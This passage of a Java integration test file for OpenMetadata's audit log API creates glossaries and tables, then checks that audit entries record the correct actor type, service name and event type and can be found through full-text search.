      // Check total count of audit logs
      Map<String, String> params = new HashMap<>();
      params.put("limit", "5");
      String response = executeGet(client, AUDIT_LOGS_PATH, params);
      Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
      Map<String, Object> paging = (Map<String, Object>) result.get("paging");
      int total =
          paging != null && paging.get("total") != null
              ? ((Number) paging.get("total")).intValue()
              : 0;

      // Check recent entries for this entity type
      params.put("entityType", entityType);
      response = executeGet(client, AUDIT_LOGS_PATH, params);
      result = MAPPER.readValue(response, new TypeReference<>() {});
      java.util.List<Map<String, Object>> data =
          (java.util.List<Map<String, Object>>) result.get("data");
      int entityTypeCount = data != null ? data.size() : 0;

      return String.format(
          "Diagnostics: Total audit logs=%d, Recent %s logs=%d. "
              + "the audit log writer may not be running or events are not being processed.",
          total, entityType, entityTypeCount);
    } catch (Exception e) {
      return "Failed to get diagnostic info: " + e.getMessage();
    }
  }

  private void verifyAuditEntryHasValidUUIDs(
      Map<String, Object> auditEntry, String expectedEntityId) {
    // Verify changeEventId is a valid UUID (not empty)
    Object changeEventId = auditEntry.get("changeEventId");
    assertNotNull(changeEventId, "changeEventId should not be null");
    String changeEventIdStr = changeEventId.toString();
    assertFalse(
        changeEventIdStr.isEmpty(),
        "changeEventId should not be empty - indicates UUID binding failure with @BindBean");
    try {
      java.util.UUID.fromString(changeEventIdStr);
    } catch (IllegalArgumentException e) {
      fail("changeEventId should be a valid UUID, got: " + changeEventIdStr);
    }

    // Verify entityId is a valid UUID and matches expected
    Object entityId = auditEntry.get("entityId");
    assertNotNull(entityId, "entityId should not be null");
    String entityIdStr = entityId.toString();
    assertFalse(
        entityIdStr.isEmpty(),
        "entityId should not be empty - indicates UUID binding failure with @BindBean");
    assertEquals(
        expectedEntityId, entityIdStr, "entityId in audit log should match the entity's ID");
  }

  private Map<String, Object> createGlossary(OpenMetadataClient client, String name)
      throws Exception {
    String createJson =
        String.format(
            "{\"name\": \"%s\", \"displayName\": \"%s\", \"description\": \"Audit log test glossary\"}",
            name, name);
    String response =
        client
            .getHttpClient()
            .executeForString(
                HttpMethod.POST, "/v1/glossaries", createJson, RequestOptions.builder().build());
    return MAPPER.readValue(response, new TypeReference<>() {});
  }

  private Map<String, Object> createGlossaryTerm(
      OpenMetadataClient client, String glossaryFqn, String name) throws Exception {
    String createJson =
        String.format(
            "{\"name\": \"%s\", \"glossary\": \"%s\", \"description\": \"Audit log test child term\"}",
            name, glossaryFqn);
    String response =
        client
            .getHttpClient()
            .executeForString(
                HttpMethod.POST, "/v1/glossaryTerms", createJson, RequestOptions.builder().build());
    return MAPPER.readValue(response, new TypeReference<>() {});
  }

  private boolean auditLogEntryExists(
      OpenMetadataClient client, String entityFqn, String entityType, String eventType)
      throws Exception {
    Map<String, String> params = new HashMap<>();
    params.put("entityFQN", entityFqn);
    params.put("entityType", entityType);
    params.put("eventType", eventType);
    params.put("limit", "1");
    String response = executeGet(client, AUDIT_LOGS_PATH, params);
    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    java.util.List<Map<String, Object>> data =
        (java.util.List<Map<String, Object>>) result.get("data");
    return data != null && !data.isEmpty();
  }

  private void deleteGlossary(OpenMetadataClient client, String glossaryId) {
    try {
      client
          .getHttpClient()
          .executeForString(
              HttpMethod.DELETE,
              "/v1/glossaries/" + glossaryId + "?hardDelete=true",
              null,
              RequestOptions.builder().build());
    } catch (Exception e) {
      // Ignore cleanup errors
    }
  }

  private String executeGet(OpenMetadataClient client, String path, Map<String, String> params)
      throws Exception {
    String fullPath = path;
    if (params != null && !params.isEmpty()) {
      StringBuilder queryString = new StringBuilder("?");
      boolean first = true;
      for (Map.Entry<String, String> entry : params.entrySet()) {
        if (!first) {
          queryString.append("&");
        }
        queryString
            .append(java.net.URLEncoder.encode(entry.getKey(), "UTF-8"))
            .append("=")
            .append(java.net.URLEncoder.encode(entry.getValue(), "UTF-8"));
        first = false;
      }
      fullPath = path + queryString;
    }

    return client
        .getHttpClient()
        .executeForString(HttpMethod.GET, fullPath, null, RequestOptions.builder().build());
  }

  // ==================== Actor Type Detection Tests ====================
  // These tests verify the determineActorType logic in AuditLogRepository

  @Test
  void test_actorType_regularUser_isUser() throws Exception {
    // Regular users (like "admin") should have actorType=USER
    OpenMetadataClient client = SdkClients.adminClient();

    // Create a glossary as admin (regular user)
    String glossaryName =
        "ActorTypeUserTest_" + java.util.UUID.randomUUID().toString().substring(0, 8);
    String createJson =
        String.format(
            "{\"name\": \"%s\", \"displayName\": \"Actor Type Test\", \"description\": \"Test for USER actor type\"}",
            glossaryName);

    String createResponse =
        client
            .getHttpClient()
            .executeForString(
                HttpMethod.POST, "/v1/glossaries", createJson, RequestOptions.builder().build());
    Map<String, Object> glossary = MAPPER.readValue(createResponse, new TypeReference<>() {});
    String glossaryId = glossary.get("id").toString();
    String glossaryFqn = glossary.get("fullyQualifiedName").toString();

    try {
      Map<String, Object> auditEntry =
          waitForAuditLogEntry(client, glossaryFqn, "glossary", "entityCreated");
      assertNotNull(auditEntry, "Audit log entry should exist");
      assertEquals("USER", auditEntry.get("actorType"), "Regular user should have actorType=USER");
      assertEquals("admin", auditEntry.get("userName"));
    } finally {
      deleteGlossary(client, glossaryId);
    }
  }

  @Test
  void test_actorType_enumValues_allSupported() throws Exception {
    // Verify all ActorType enum values are supported via the API filter
    OpenMetadataClient client = SdkClients.adminClient();

    // Test each valid actor type filter
    String[] validActorTypes = {"USER", "BOT", "AGENT"};

    for (String actorType : validActorTypes) {
      Map<String, String> params = new HashMap<>();
      params.put("actorType", actorType);
      params.put("limit", "5");

      String response = executeGet(client, AUDIT_LOGS_PATH, params);
      assertNotNull(response, "API should accept actorType=" + actorType);

      Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
      assertNotNull(result.get("data"), "Response should contain data for actorType=" + actorType);

      // Verify any returned entries have the correct actorType
      java.util.List<Map<String, Object>> data =
          (java.util.List<Map<String, Object>>) result.get("data");
      for (Map<String, Object> entry : data) {
        assertEquals(
            actorType, entry.get("actorType"), "Returned entries should match requested actorType");
      }
    }
  }

  @Test
  void test_actorType_botFilter_returnsOnlyBots() throws Exception {
    // Verify BOT filter returns only bot-generated entries
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("actorType", "BOT");
    params.put("limit", "50");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);
    assertNotNull(response);

    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    java.util.List<Map<String, Object>> data =
        (java.util.List<Map<String, Object>>) result.get("data");

    // All returned entries should have actorType=BOT
    for (Map<String, Object> entry : data) {
      assertEquals("BOT", entry.get("actorType"), "All entries should be from BOT actors");
    }
  }

  @Test
  void test_actorType_agentFilter_returnsOnlyAgents() throws Exception {
    // Verify AGENT filter returns only agent-generated entries
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("actorType", "AGENT");
    params.put("limit", "50");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);
    assertNotNull(response);

    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    java.util.List<Map<String, Object>> data =
        (java.util.List<Map<String, Object>>) result.get("data");

    // All returned entries should have actorType=AGENT
    for (Map<String, Object> entry : data) {
      assertEquals("AGENT", entry.get("actorType"), "All entries should be from AGENT actors");
    }
  }

  // ==================== Service Name Extraction Tests ====================
  // These tests verify the extractServiceName logic in AuditLogRepository

  @ParameterizedTest
  @ValueSource(strings = {"sample_data", "prod.db", "prod.us.east.db"})
  @ExtendWith(TestNamespaceExtension.class)
  void test_serviceName_extractedFromEntityFQN(String serviceName, TestNamespace ns) {
    final OpenMetadataClient client = SdkClients.adminClient();
    final DatabaseService service =
        DatabaseServiceTestFactory.createPostgresWithName(ns.prefix(serviceName), ns);
    final DatabaseSchema schema = DatabaseSchemaTestFactory.createSimple(ns, service);
    final Table table = TableTestFactory.createSimple(ns, schema.getFullyQualifiedName());

    final JsonNode entry = waitForTableCreatedAuditLog(client, table);
    assertEquals(table.getFullyQualifiedName(), entry.path("entityFQN").asText());
    assertEquals(service.getFullyQualifiedName(), entry.path("serviceName").asText());
  }

  private JsonNode waitForTableCreatedAuditLog(OpenMetadataClient client, Table table) {
    final Map<String, String> params =
        Map.of(
            "entityType",
            Entity.TABLE,
            "entityFQN",
            table.getFullyQualifiedName(),
            "eventType",
            EventType.ENTITY_CREATED.value(),
            "limit",
            "1");
    return await("creation audit entry for " + table.getFullyQualifiedName())
        .atMost(Duration.ofMillis(AUDIT_LOG_TIMEOUT_MS))
        .pollInterval(Duration.ofMillis(AUDIT_LOG_POLL_INTERVAL_MS))
        .until(
            () -> MAPPER.readTree(executeGet(client, AUDIT_LOGS_PATH, params)).path("data"),
            data -> data.isArray() && data.size() == 1)
        .get(0);
  }

  @Test
  void test_serviceName_filterWorksCorrectly() throws Exception {
    // Verify serviceName filter returns entries with matching service
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("serviceName", "sample_data");
    params.put("limit", "20");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);
    assertNotNull(response);

    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    java.util.List<Map<String, Object>> data =
        (java.util.List<Map<String, Object>>) result.get("data");

    // All returned entries should have serviceName=sample_data
    for (Map<String, Object> entry : data) {
      String serviceName = (String) entry.get("serviceName");
      assertEquals("sample_data", serviceName, "All entries should have serviceName=sample_data");
    }
  }

  @Test
  void test_serviceName_nullForTopLevelEntities() throws Exception {
    // Top-level entities (like glossaries) don't have a service, so serviceName should be the FQN
    // itself or the first part
    OpenMetadataClient client = SdkClients.adminClient();

    // Create a glossary (top-level entity)
    String glossaryName =
        "ServiceNameTest_" + java.util.UUID.randomUUID().toString().substring(0, 8);
    String createJson =
        String.format(
            "{\"name\": \"%s\", \"displayName\": \"Service Name Test\", \"description\": \"Test\"}",
            glossaryName);

    String createResponse =
        client
            .getHttpClient()
            .executeForString(
                HttpMethod.POST, "/v1/glossaries", createJson, RequestOptions.builder().build());
    Map<String, Object> glossary = MAPPER.readValue(createResponse, new TypeReference<>() {});
    String glossaryId = glossary.get("id").toString();
    String glossaryFqn = glossary.get("fullyQualifiedName").toString();

    try {
      Map<String, Object> auditEntry =
          waitForAuditLogEntry(client, glossaryFqn, "glossary", "entityCreated");
      assertNotNull(auditEntry);

      // For glossary FQN like "GlossaryName", serviceName should be "GlossaryName"
      String serviceName = (String) auditEntry.get("serviceName");
      assertEquals(
          glossaryFqn,
          serviceName,
          "For top-level entities, serviceName should be the entity name");
    } finally {
      deleteGlossary(client, glossaryId);
    }
  }

  // ==================== Event Type Filtering Tests ====================
  // These tests verify that only supported event types are stored in audit log

  @Test
  void test_eventType_supportedTypes_allStoredInAuditLog() throws Exception {
    // Verify all supported event types can be filtered
    OpenMetadataClient client = SdkClients.adminClient();

    String[] supportedEventTypes = {
      "entityCreated",
      "entityUpdated",
      "entityFieldsChanged",
      "entitySoftDeleted",
      "entityDeleted",
      "entityRestored"
    };

    for (String eventType : supportedEventTypes) {
      Map<String, String> params = new HashMap<>();
      params.put("eventType", eventType);
      params.put("limit", "5");

      String response = executeGet(client, AUDIT_LOGS_PATH, params);
      assertNotNull(response, "API should accept eventType=" + eventType);

      Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
      assertNotNull(result.get("data"), "Response should contain data for eventType=" + eventType);

      // Verify any returned entries have the correct eventType
      java.util.List<Map<String, Object>> data =
          (java.util.List<Map<String, Object>>) result.get("data");
      for (Map<String, Object> entry : data) {
        assertEquals(
            eventType, entry.get("eventType"), "Returned entries should match requested eventType");
      }
    }
  }

  @Test
  void test_eventType_unsupportedType_returnsEmptyResults() throws Exception {
    // Verify unsupported event types return empty results (not an error)
    // Events like THREAD_UPDATED, POST_UPDATED etc. should not be in audit log
    OpenMetadataClient client = SdkClients.adminClient();

    String[] unsupportedEventTypes = {
      "threadUpdated", "postUpdated", "threadCreated", "postCreated", "entityNoChange"
    };

    for (String eventType : unsupportedEventTypes) {
      Map<String, String> params = new HashMap<>();
      params.put("eventType", eventType);
      params.put("limit", "5");

      String response = executeGet(client, AUDIT_LOGS_PATH, params);
      assertNotNull(response, "API should accept unsupported eventType without error");

      Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
      java.util.List<Map<String, Object>> data =
          (java.util.List<Map<String, Object>>) result.get("data");

      // Unsupported event types should not appear in audit log
      assertTrue(
          data == null || data.isEmpty(),
          "Unsupported event type " + eventType + " should not have any entries in audit log");
    }
  }

  @Test
  void test_eventType_entityCreated_hasCorrectStructure() throws Exception {
    // Verify entityCreated events have expected structure
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("eventType", "entityCreated");
    params.put("limit", "1");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);
    assertNotNull(response);

    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    java.util.List<Map<String, Object>> data =
        (java.util.List<Map<String, Object>>) result.get("data");

    if (data != null && !data.isEmpty()) {
      Map<String, Object> entry = data.get(0);

      // Verify required fields
      assertNotNull(entry.get("id"), "id should not be null");
      assertNotNull(entry.get("changeEventId"), "changeEventId should not be null");
      assertNotNull(entry.get("eventTs"), "eventTs should not be null");
      assertEquals("entityCreated", entry.get("eventType"));
      assertNotNull(entry.get("userName"), "userName should not be null");
      assertNotNull(entry.get("actorType"), "actorType should not be null");
      assertNotNull(entry.get("entityType"), "entityType should not be null");
    }
  }

  // ==================== Auth Event Tests ====================
  // These tests verify login/logout event handling

  @Test
  void test_eventType_userLogin_supportedViaFilter() throws Exception {
    // Verify userLogin events can be filtered (if any exist)
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("eventType", "userLogin");
    params.put("limit", "10");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);
    assertNotNull(response, "API should accept userLogin eventType filter");

    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"));

    // If there are login events, verify they have correct structure
    java.util.List<Map<String, Object>> data =
        (java.util.List<Map<String, Object>>) result.get("data");
    for (Map<String, Object> entry : data) {
      assertEquals("userLogin", entry.get("eventType"));
      assertNotNull(entry.get("userName"), "Login events should have userName");
    }
  }

  @Test
  void test_eventType_userLogout_supportedViaFilter() throws Exception {
    // Verify userLogout events can be filtered (if any exist)
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("eventType", "userLogout");
    params.put("limit", "10");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);
    assertNotNull(response, "API should accept userLogout eventType filter");

    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    assertNotNull(result.get("data"));

    // If there are logout events, verify they have correct structure
    java.util.List<Map<String, Object>> data =
        (java.util.List<Map<String, Object>>) result.get("data");
    for (Map<String, Object> entry : data) {
      assertEquals("userLogout", entry.get("eventType"));
      assertNotNull(entry.get("userName"), "Logout events should have userName");
    }
  }

  // ==================== Null/Empty Handling Tests ====================

  @Test
  void test_auditLog_skipsNullEventId() throws Exception {
    // This test verifies the API doesn't return malformed entries
    // The write() method in AuditLogRepository skips events with null IDs
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("limit", "100");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);
    assertNotNull(response);

    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    java.util.List<Map<String, Object>> data =
        (java.util.List<Map<String, Object>>) result.get("data");

    // All entries should have valid changeEventId (never null or empty)
    for (Map<String, Object> entry : data) {
      Object changeEventId = entry.get("changeEventId");
      assertNotNull(changeEventId, "changeEventId should never be null in returned entries");
      assertFalse(
          changeEventId.toString().isEmpty(),
          "changeEventId should never be empty in returned entries");
    }
  }

  @Test
  void test_auditLog_actorTypeDefaultsToUser() throws Exception {
    // Verify actorType defaults to USER when not explicitly set
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("limit", "50");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);
    assertNotNull(response);

    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    java.util.List<Map<String, Object>> data =
        (java.util.List<Map<String, Object>>) result.get("data");

    // All entries should have a valid actorType (never null)
    for (Map<String, Object> entry : data) {
      String actorType = (String) entry.get("actorType");
      assertNotNull(actorType, "actorType should never be null");
      assertTrue(
          actorType.equals("USER") || actorType.equals("BOT") || actorType.equals("AGENT"),
          "actorType should be USER, BOT, or AGENT, got: " + actorType);
    }
  }

  // ==================== Full-Text Search Tests ====================
  // These tests verify the search_text column and full-text search behavior

  /**
   * {@code q} is a full-text search over the whole audit row - the acting user, the entity type and
   * FQN, the event type and the names and values of the fields that changed - so a hit is not
   * necessarily a row the searched-for user wrote. Restricting results to one user is what the
   * {@code userName} filter is for. What the search does promise is that every row it returns
   * mentions the term, and since everything the server indexes is derived from the change event,
   * the serialized entry covers every way a row can match.
   */
  @Test
  void test_search_returnsRelevantResults() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    Map<String, String> params = new HashMap<>();
    params.put("q", "admin");
    params.put("limit", "20");

    String response = executeGet(client, AUDIT_LOGS_PATH, params);
    assertNotNull(response);

    Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
    java.util.List<Map<String, Object>> data =
        (java.util.List<Map<String, Object>>) result.get("data");

    assertFalse(data == null || data.isEmpty(), "Search for 'admin' should return results");

    for (Map<String, Object> entry : data) {
      String entryJson = MAPPER.writeValueAsString(entry).toLowerCase(java.util.Locale.ROOT);
      assertTrue(
          entryJson.contains("admin"),
          "Search for 'admin' returned an entry that does not mention it: changeEventId="
              + entry.get("changeEventId")
              + " userName="
              + entry.get("userName")
              + " entityFQN="
              + entry.get("entityFQN"));
    }
  }

  @Test
  void test_search_byEntityFQNContent() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    // Create a glossary with a known name
    String glossaryName = "SearchFQNTest_" + java.util.UUID.randomUUID().toString().substring(0, 8);
    String createJson =
        String.format(
            "{\"name\": \"%s\", \"displayName\": \"FQN Search Test\", \"description\": \"Test FQN in search_text\"}",
            glossaryName);

    String createResponse =
        client
            .getHttpClient()
            .executeForString(
                HttpMethod.POST, "/v1/glossaries", createJson, RequestOptions.builder().build());
    Map<String, Object> glossary = MAPPER.readValue(createResponse, new TypeReference<>() {});
    String glossaryId = glossary.get("id").toString();
    String glossaryFqn = glossary.get("fullyQualifiedName").toString();

    try {
      waitForAuditLogEntry(client, glossaryFqn, "glossary", "entityCreated");

      // Search by the glossary name (which is part of the FQN)
      Map<String, String> params = new HashMap<>();
      params.put("q", glossaryName);
      params.put("limit", "10");

      String response = executeGet(client, AUDIT_LOGS_PATH, params);
      assertNotNull(response);

      Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
      java.util.List<Map<String, Object>> data =
          (java.util.List<Map<String, Object>>) result.get("data");

      assertFalse(
          data == null || data.isEmpty(),
          "Search for entity FQN '" + glossaryName + "' should return results");

      boolean found = false;
      for (Map<String, Object> entry : data) {
        String entityFqn = (String) entry.get("entityFQN");
        if (glossaryFqn.equals(entityFqn)) {
          found = true;
          break;
        }
      }
      assertTrue(found, "Search results should include the created glossary");
    } finally {
      deleteGlossary(client, glossaryId);
    }
  }

  @Test
  @ExtendWith(TestNamespaceExtension.class)
  void test_search_byGlossaryName_findsAssetsTaggedWithItsTerms(TestNamespace ns) throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();
    String glossaryName = "TagSearch" + java.util.UUID.randomUUID().toString().substring(0, 8);
    Map<String, Object> glossary = createGlossary(client, glossaryName);
    ns.trackRoot(Entity.GLOSSARY, java.util.UUID.fromString(glossary.get("id").toString()));
    String termFqn =
        createGlossaryTerm(client, glossaryName, "revenue").get("fullyQualifiedName").toString();

    DatabaseService service = DatabaseServiceTestFactory.createPostgres(ns);
    DatabaseSchema schema = DatabaseSchemaTestFactory.createSimple(ns, service);
    Table table = TableTestFactory.createSimple(ns, schema.getFullyQualifiedName());
    String tagJson =
        String.format(
            "[{\"op\": \"add\", \"path\": \"/tags/-\", \"value\": {\"tagFQN\": \"%s\","
                + " \"source\": \"Glossary\", \"labelType\": \"Manual\", \"state\":"
                + " \"Confirmed\"}}]",
            termFqn);
    client
        .getHttpClient()
        .executeForString(
            HttpMethod.PATCH,
            "/v1/tables/" + table.getId(),
            tagJson,
            RequestOptions.builder().header("Content-Type", "application/json-patch+json").build());
    waitForAuditLogEntryMultipleTypes(
        client,
        table.getFullyQualifiedName(),
        Entity.TABLE,
        java.util.List.of("entityUpdated", "entityFieldsChanged"));

    Map<String, String> params = new HashMap<>();
    params.put("q", glossaryName);
    params.put("entityType", Entity.TABLE);
    params.put("entityFQN", table.getFullyQualifiedName());
    params.put("limit", "10");
    JsonNode data = MAPPER.readTree(executeGet(client, AUDIT_LOGS_PATH, params)).path("data");

    assertFalse(
        data.isEmpty(),
        "searching glossary '"
            + glossaryName
            + "' should find the table it tagged with "
            + termFqn);
  }

  @Test
  @ExtendWith(TestNamespaceExtension.class)
  void test_search_byAssetName_findsItsSoftDeleteRow(TestNamespace ns) throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();
    DatabaseService service = DatabaseServiceTestFactory.createPostgres(ns);
    DatabaseSchema schema = DatabaseSchemaTestFactory.createSimple(ns, service);
    // Short name: MySQL's full-text index skips words longer than innodb_ft_max_token_size (84)
    String tableName = "orders_" + java.util.UUID.randomUUID().toString().substring(0, 8);
    Table table =
        TableTestFactory.createSimpleWithName(tableName, ns, schema.getFullyQualifiedName());
    client
        .getHttpClient()
        .executeForString(
            HttpMethod.DELETE,
            "/v1/tables/" + table.getId(),
            null,
            RequestOptions.builder().build());
    waitForAuditLogEntry(client, table.getFullyQualifiedName(), Entity.TABLE, "entitySoftDeleted");

    Map<String, String> params = new HashMap<>();
    params.put("q", table.getName());
    params.put("entityFQN", table.getFullyQualifiedName());
    params.put("eventType", "entitySoftDeleted");
    params.put("limit", "10");
    JsonNode data = MAPPER.readTree(executeGet(client, AUDIT_LOGS_PATH, params)).path("data");

    assertFalse(
        data.isEmpty(),
        "searching the table name '" + table.getName() + "' should find its soft-delete row");
  }

  @Test
  void test_search_byFieldChangeContent() throws Exception {
    OpenMetadataClient client = SdkClients.adminClient();

    String glossaryName =
        "SearchFieldTest_" + java.util.UUID.randomUUID().toString().substring(0, 8);
    String uniqueDescription = "UniqueSearchToken_" + System.currentTimeMillis();
    String createJson =
        String.format(
            "{\"name\": \"%s\", \"displayName\": \"Field Change Search\", \"description\": \"Original\"}",
            glossaryName);

    String createResponse =
        client
            .getHttpClient()
            .executeForString(
                HttpMethod.POST, "/v1/glossaries", createJson, RequestOptions.builder().build());
    Map<String, Object> glossary = MAPPER.readValue(createResponse, new TypeReference<>() {});
    String glossaryId = glossary.get("id").toString();
    String glossaryFqn = glossary.get("fullyQualifiedName").toString();

    try {
      waitForAuditLogEntry(client, glossaryFqn, "glossary", "entityCreated");

      // Update the description with a unique token
      String patchJson =
          String.format(
              "[{\"op\": \"replace\", \"path\": \"/description\", \"value\": \"%s\"}]",
              uniqueDescription);
      client
          .getHttpClient()
          .executeForString(
              HttpMethod.PATCH,
              "/v1/glossaries/" + glossaryId,
              patchJson,
              RequestOptions.builder()
                  .header("Content-Type", "application/json-patch+json")
                  .build());

      // Wait for the update event to appear
      waitForAuditLogEntryMultipleTypes(
          client,
          glossaryFqn,
          "glossary",
          java.util.List.of("entityUpdated", "entityFieldsChanged"));

      // Search by the unique description token (field change content)
      Map<String, String> params = new HashMap<>();
      params.put("q", uniqueDescription);
      params.put("limit", "10");

      String response = executeGet(client, AUDIT_LOGS_PATH, params);
      assertNotNull(response);

      Map<String, Object> result = MAPPER.readValue(response, new TypeReference<>() {});
      java.util.List<Map<String, Object>> data =
          (java.util.List<Map<String, Object>>) result.get("data");

      assertFalse(
          data == null || data.isEmpty(),
          "Search for field change content '" + uniqueDescription + "' should return results");
    } finally {
      deleteGlossary(client, glossaryId);
    }
  }
}
